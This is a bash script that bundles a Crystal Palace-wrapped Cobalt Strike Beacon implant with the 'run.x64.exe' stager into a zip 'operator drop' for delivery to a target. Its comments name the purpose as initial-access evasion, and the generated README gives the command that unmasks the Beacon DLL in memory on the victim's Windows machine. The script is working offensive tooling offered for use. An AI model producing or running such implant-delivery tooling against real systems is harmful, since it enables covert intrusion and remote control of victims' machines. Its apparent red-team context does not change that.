#!/usr/bin/env bash
#
# bundle-implant.sh — package a Crystal-wrapped Beacon PICO together with the
# Crystal Palace 'run.x64.exe' demo stager into a single operator drop.
#
# Use case A (primary): initial-access evasion. The operator delivers BOTH
# files to the target and executes:
#     run.x64.exe <implant>.bin
# This invokes the Crystal Palace loader, which unmasks the Beacon DLL in
# memory and runs it under the evasion stack.
#
# Note: in normal CS use, crystalkit.cna handles Beacon wrapping automatically
# via BEACON_RDLL_GENERATE. Use this script for manual/external delivery only.
#
# Required env:
#   CRYSTAL_PALACE_HOME  Crystal Palace dist/ dir (provides run.x64.exe)
#
# Usage:
#   ./bundle-implant.sh <implant.bin> [output.zip]

set -euo pipefail

SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
[[ -f "$SCRIPT_DIR/.crystalenv" ]] && source "$SCRIPT_DIR/.crystalenv"

: "${CRYSTAL_PALACE_HOME:?Set CRYSTAL_PALACE_HOME or create cobalt-glue/.crystalenv with CRYSTAL_PALACE_HOME=<path>}"

IMPLANT_BIN="${1:?Usage: bundle-implant.sh <implant.bin> [output.zip]}"
OUTPUT="${2:-./build/crystal-implant-drop.zip}"

if [[ ! -f "$IMPLANT_BIN" ]]; then
    echo "error: PICO not found: $IMPLANT_BIN" >&2
    exit 2
fi

STAGER="$CRYSTAL_PALACE_HOME/demo/run.x64.exe"
if [[ ! -f "$STAGER" ]]; then
    echo "error: run.x64.exe not found at $STAGER" >&2
    echo "       It ships with the Crystal Palace distribution (demo/ folder)." >&2
    exit 2
fi

BUILD_DIR="$(dirname "$OUTPUT")"
mkdir -p "$BUILD_DIR"
OUTPUT_ABS="$(cd "$BUILD_DIR" && pwd)/$(basename "$OUTPUT")"

STAGE="$(mktemp -d)"
trap 'rm -rf "$STAGE"' EXIT

cp "$STAGER"      "$STAGE/run.x64.exe"
cp "$IMPLANT_BIN" "$STAGE/$(basename "$IMPLANT_BIN")"

cat > "$STAGE/README.txt" <<EOF
Crystal-wrapped Beacon — operator drop bundle.

Files:
  run.x64.exe         Crystal Palace stager (BSD-3-Clause, (c) 2025 Raphael Mudge)
  $(basename "$IMPLANT_BIN")    PICO blob containing the Beacon + Crystal Palace evasion

Execute on target (Windows x64):
  run.x64.exe $(basename "$IMPLANT_BIN")
EOF

( cd "$STAGE" && zip -q -r "$OUTPUT_ABS" . )

echo "[+] Operator drop bundle ready: $OUTPUT_ABS"
echo "    Contents:"
unzip -l "$OUTPUT_ABS"
